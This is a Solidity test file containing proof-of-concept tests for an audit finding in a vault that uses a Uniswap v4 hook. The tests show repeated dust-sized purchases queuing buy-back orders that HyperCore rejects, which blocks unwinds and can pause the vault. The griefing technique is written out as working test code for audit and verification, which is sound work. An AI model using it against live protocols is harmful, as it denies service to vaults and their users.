// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IPoolManager} from "@uniswap/v4-core/src/interfaces/IPoolManager.sol";
import {TickMath} from "@uniswap/v4-core/src/libraries/TickMath.sol";
import {PoolSwapTest} from "@uniswap/v4-core/src/test/PoolSwapTest.sol";

import {ISeiz3Vault} from "../../src/interfaces/ISeiz3Vault.sol";
import {Units} from "../../src/libs/Units.sol";
import {HyperCoreGateway} from "../../src/remote/HyperCoreGateway.sol";
import {RemoteBase} from "./RemoteBase.sol";

/// @notice Audit finding 12 (.solidity-auditor/runs/20261223-030250/full-report.md): the hook sells any amount down to
///         one Core size unit. HyperCore rejects orders under $10, so the buy-back of such a sale never fills, and while
///         it is in flight the vault can't unwind. A buyer can also leave so little stock that the last buy-back is
///         rejected for good, which pauses the vault.
/// @dev HyperCore's minimum is played by `_settle`; MockHyperCore has none. The pool stays at the price before the crash,
///      over the hook's ask, so the vault sells whatever the hook lets it.
contract SmallHookFillTest is RemoteBase {
    uint256 internal constant UNIT = 10 ** (18 - SZ_DEC); // one Core size unit in NVDAx
    uint256 internal constant CORE_MINIMUM = 10e6; // USDC, 6 dec: HyperCore rejects an order worth less

    address internal buyer = makeAddr("buyer");
    address internal borrower2 = makeAddr("borrower2");

    function setUp() public override {
        super.setUp();
        _openBorrower(borrower2, COLLATERAL, 7600);
        usdc.mint(buyer, type(uint128).max);
        vm.prank(buyer);
        usdc.approve(address(swapRouter), type(uint256).max);
        _setPrice(CRASH_PX);
    }

    // ─── proof of concept: these pass on the vulnerable hook ──────────────

    /// @dev One unit: HyperCore rejects the buy-back, and until the vault knows that, it can't sell its own stock.
    function test_poc_aDustPurchaseQueuesABuyBackHyperCoreRejects() public {
        _hold(SEIZE);
        _buy(UNIT);
        assertEq(vault.inventory(), SEIZE - UNIT, "the vault sold one unit");
        assertLt(_orderValue(gateway.actionCount()), CORE_MINIMUM, "and queued an order HyperCore won't take");

        vm.expectRevert(ISeiz3Vault.HedgePending.selector);
        vault.unwindStep();

        int64 short = core.szi(hedge);
        _settle();
        assertEq(core.szi(hedge), short, "nothing was bought back");
    }

    /// @dev A buyer who comes back after every sync keeps the vault from unwinding for as long as it likes.
    function test_poc_dustPurchasesBlockEveryUnwind() public {
        _hold(SEIZE);
        uint256 end = vm.getBlockTimestamp() + 3 * risk.cooldown();
        uint256 purchases;
        while (vm.getBlockTimestamp() < end) {
            _buy(UNIT);
            ++purchases;
            vm.expectRevert(ISeiz3Vault.HedgePending.selector);
            vault.unwindStep();
            _settle();
        }
        assertEq(vault.lastUnwindAt(), 0, "three cooldowns and not one unwind");
        assertEq(vault.inventory(), SEIZE - purchases * UNIT, "for one unit of stock per sync");
    }

    /// @dev The buyer leaves one unit of stock. Once that is sold, by anyone, the short of one unit can't be closed: the
    ///      vault retries, pauses, and is out of the next liquidation.
    function test_poc_aPurchaseLeavesAShortTooSmallToClose() public {
        uint256 stock = Units.fromCoreSize(risk.get().maxUnhedged, SZ_DEC);
        _hold(stock);
        _buy(stock - UNIT);
        _settle();
        _buy(UNIT);
        assertEq(vault.inventory(), 0);

        for (uint256 i; i < risk.get().maxTries; ++i) {
            _settle();
        }
        assertEq(core.szi(hedge), -1, "the short is still open");
        assertEq(vault.pauseFlags(), vault.PAUSE_HEDGE());

        vm.prank(keeper);
        vm.expectRevert(ISeiz3Vault.VaultPaused.selector);
        vault.liquidate(market, borrower2, SEIZE);
    }

    // ─── helpers ──────────────────────────────────────────────────────────

    /// @dev The vault Idle, with `stock` NVDAx and a short of the same size.
    function _hold(uint256 stock) internal {
        _liquidate(stock);
        _settle();
        assertEq(core.szi(hedge), -_coreUnits(stock), "setup: hedged");
    }

    /// @dev The relayer places the order in flight, HyperCore takes it only if it is worth enough, the keeper syncs.
    function _settle() internal {
        uint64 n = gateway.actionCount();
        if (n != gateway.executedNonce() && _orderValue(n) < CORE_MINIMUM) core.setDropNext(1);
        _relay();
        _sync();
    }

    /// @dev What a gateway order is worth in USDC (6 dec), at its limit price.
    function _orderValue(uint64 nonce) internal view returns (uint256) {
        HyperCoreGateway.Order memory o = gateway.orders(nonce);
        return uint256(o.sz) * o.limitPx / 1e10; // both have 8 decimals
    }

    /// @dev Buy exactly `nvdaxOut` on the vault's pool. What the hook doesn't sell comes from the curve.
    function _buy(uint256 nvdaxOut) internal {
        bool zeroForOne = !nvdax0;
        vm.prank(buyer);
        swapRouter.swap(
            key,
            IPoolManager.SwapParams({
                zeroForOne: zeroForOne,
                amountSpecified: int256(nvdaxOut),
                sqrtPriceLimitX96: zeroForOne ? TickMath.MIN_SQRT_PRICE + 1 : TickMath.MAX_SQRT_PRICE - 1
            }),
            PoolSwapTest.TestSettings({takeClaims: false, settleUsingBurn: false}),
            ""
        );
    }
}
